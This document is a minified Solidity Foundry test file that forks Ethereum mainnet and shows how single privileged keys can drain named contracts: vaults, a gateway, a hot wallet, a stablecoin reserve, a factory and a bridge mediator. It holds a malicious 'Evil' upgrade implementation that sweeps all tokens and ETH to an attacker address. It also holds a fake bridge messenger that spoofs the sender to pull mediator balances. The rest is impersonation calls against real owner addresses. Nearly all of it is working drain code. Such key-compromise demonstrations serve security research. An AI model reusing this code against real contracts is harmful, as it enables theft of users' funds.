// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm{function createSelectFork(string calldata,uint256) external returns(uint256);function envString(string calldata) external returns(string memory);function prank(address) external;function expectRevert() external;}
interface IE{function balanceOf(address) external view returns(uint256);}
interface IV{function grantRole(bytes32,address) external;function transferErc20(address,address,uint256) external;function transferEther(address,uint256) external;function upgradeToAndCall(address,bytes calldata) external payable;}
interface IH{struct T{address token;address to;uint256 amount;}struct E{address to;uint256 amount;}function batchTransferMultipleERC20(T[] calldata,uint256) external;function batchTransferETH(E[] calldata,uint256) external;}
interface IR{function withdrawReserve(address,uint256,address) external;}
interface IF{function update(address) external;}
contract Evil{function proxiableUUID() external pure returns(bytes32){return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;}
 function take(address[] calldata t,address to) external{for(uint i;i<t.length;i++){uint256 b=IE(t[i]).balanceOf(address(this));if(b>0){(bool k,)=t[i].call(abi.encodeWithSignature("transfer(address,uint256)",to,b));require(k);}}(bool ok,)=to.call{value:address(this).balance}("");require(ok);}}
contract Amb{address m;constructor(address x){m=x;}function messageSender() external view returns(address){return m;}function messageId() external pure returns(bytes32){return bytes32(uint256(99));}function go(address o,address t,address to,uint256 v) external{(bool ok,bytes memory r)=o.call(abi.encodeWithSignature("handleNativeTokens(address,address,uint256)",t,to,v));if(!ok){assembly{revert(add(r,32),mload(r))}}}}
interface IO{function mediatorContractOnOtherSide() external view returns(address);function setBridgeContract(address) external;function mediatorBalance(address) external view returns(uint256);}
contract OneKeyB{Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));event log_named_uint(string,uint256);
 address constant USDC=0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;address constant DAI=0x6B175474E89094C44Da98b954EedeAC495271d0F;address constant WETH=0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;address to=address(0xBEEF00001);
 function setUp() public{vm.createSelectFork(vm.envString("RPC"),26738500);}
 function test_gateway() public{address g=0x77777777Dcc4d5A8B6E418Fd04D8997ef11000eE;address o=0x2A6A86466F181721ec8ff946967b56f1AA4758c5;Evil x=new Evil();address[] memory t=new address[](1);t[0]=USDC;bytes memory d=abi.encodeCall(Evil.take,(t,to));uint256 a=IE(USDC).balanceOf(g);
  vm.expectRevert();IV(g).upgradeToAndCall(address(x),d);vm.prank(o);IV(g).upgradeToAndCall(address(x),d);require(IE(USDC).balanceOf(to)==a);emit log_named_uint("owner key took USDC",a);}
 function test_omni() public{address b=0x1715a3E4A142d8b698131108995174F37aEBA10D;address o=0x610094aB29D1bf683719d2Ce3495d8635A47bfc6;Amb m=new Amb(IO(b).mediatorContractOnOtherSide());vm.prank(o);IO(b).setBridgeContract(address(m));address[3] memory T=[USDC,DAI,WETH];
  for(uint i;i<3;i++){uint256 a=IO(b).mediatorBalance(T[i]);emit log_named_uint("mediator balance",a);m.go(b,T[i],to,a);emit log_named_uint("taken",IE(T[i]).balanceOf(to));require(IE(T[i]).balanceOf(to)==a);}}
}
contract OneKeyTest{Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));event log_named_uint(string,uint256);event log(string);
 address constant USDC=0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;address constant USDT=0xdAC17F958D2ee523a2206206994597C13D831ec7;address constant RL=0x8292Bb45bf1Ee4d140127049757C2E0fF06317eD;address constant LINK=0x514910771AF9Ca656af840dff83E8264EcF986CA;
 address to=address(0xBEEF00001);
 function setUp() public{vm.createSelectFork(vm.envString("RPC"),26738500);}
 function T() internal pure returns(address[] memory t){t=new address[](4);t[0]=USDC;t[1]=USDT;t[2]=LINK;t[3]=RL;}
 function test_hotwallet() public{address h=0xA9D1e08C7793af67e9d92fe308d5697FB81d3E43;address c=0x7830c87C02e56AFf27FA8Ab1241711331FA86F43;
  uint256 u=IE(USDC).balanceOf(h);uint256 e=h.balance;IH.T[] memory x=new IH.T[](1);x[0]=IH.T(USDC,to,u);IH.E[] memory y=new IH.E[](1);y[0]=IH.E(to,e);
  vm.expectRevert();IH(h).batchTransferMultipleERC20(x,300000);
  vm.prank(c);IH(h).batchTransferMultipleERC20(x,300000);vm.prank(c);IH(h).batchTransferETH(y,100000);
  require(IE(USDC).balanceOf(to)==u&&to.balance==e&&u>0);emit log_named_uint("controller key took USDC",u);emit log_named_uint("and ETH",e);}
 function vault(address v,address o) internal{Evil x=new Evil();bytes memory d=abi.encodeCall(Evil.take,(T(),to));uint256 a=IE(USDT).balanceOf(v);uint256 b=IE(USDC).balanceOf(v);uint256 e=v.balance;
  vm.expectRevert();IV(v).upgradeToAndCall(address(x),d);vm.prank(o);IV(v).upgradeToAndCall(address(x),d);
  require(IE(USDT).balanceOf(v)==0&&IE(USDC).balanceOf(v)==0&&v.balance==0);emit log_named_uint("USDT",a);emit log_named_uint("USDC",b);emit log_named_uint("ETH",e);}
 function test_vault446() public{vault(0x446B86A33E2a438f569B15855189e3dA28d027ba,0x52c904aBC83fD537a508F56Fc6F3D723fF5403e1);}
 function test_vaultaa1() public{vault(0xAA10db8804D076601999c7cD769e02E44a99d5B2,0xc5588FA286291c523d8fA8A30D239Aabf770dEd2);}
 function test_vaultdd2() public{vault(0xdD276dc5223d0120F9BF1776F38957CC8DA23Cb0,0xc5588FA286291c523d8fA8A30D239Aabf770dEd2);}
 function test_vault1b1() public{vault(0x1B14376ee2d46aE5c27A43D902d96D4F3F264B83,0xc5588FA286291c523d8fA8A30D239Aabf770dEd2);}
 function test_vault_admin_role() public{address v=0xAA10db8804D076601999c7cD769e02E44a99d5B2;address a=0xa5D62a25519149995045fC626E32D5c19C7D5CeD;bytes32 P=keccak256("PAYER_ROLE");bytes32 Q=keccak256("PAYEE_ROLE");uint256 b=IE(USDT).balanceOf(v);
  vm.prank(a);IV(v).grantRole(P,a);vm.prank(a);IV(v).grantRole(Q,to);vm.prank(a);IV(v).transferErc20(USDT,to,b);require(IE(USDT).balanceOf(to)==b&&b>0);emit log_named_uint("admin key alone took USDT",b);}
 function test_rlusd() public{address r=0x8CF3439D437612495da4FEB96a96d0424706a081;address o=0xe7461fa88e250a15D20D9DC1622705ea4271655d;uint256 a=IE(USDC).balanceOf(r);uint256 b=IE(RL).balanceOf(r);
  vm.expectRevert();IR(r).withdrawReserve(USDC,a,to);vm.prank(o);IR(r).withdrawReserve(USDC,a,to);vm.prank(o);IR(r).withdrawReserve(RL,b,to);require(IE(USDC).balanceOf(to)==a&&IE(RL).balanceOf(to)==b);emit log_named_uint("owner key took USDC",a);emit log_named_uint("RLUSD",b);}
 function test_factory() public{address v=0x4f0894033e21621EbB64d70E738558463622f105;Evil x=new Evil();vm.expectRevert();IF(0x4f3a473f0dC79fd06CfFbF431d1319971fCde39c).update(address(x));
  vm.prank(0x026E3E35cf95c2E9bf8A89eEEB4516931377C0f1);IF(0x4f3a473f0dC79fd06CfFbF431d1319971fCde39c).update(address(x));uint256 e=v.balance;uint256 a=IE(USDT).balanceOf(v);uint256 b=IE(USDC).balanceOf(v);Evil(v).take(T(),to);
  require(v.balance==0&&to.balance==e);emit log_named_uint("factory key took ETH",e);emit log_named_uint("USDT",a);emit log_named_uint("USDC",b);}
}
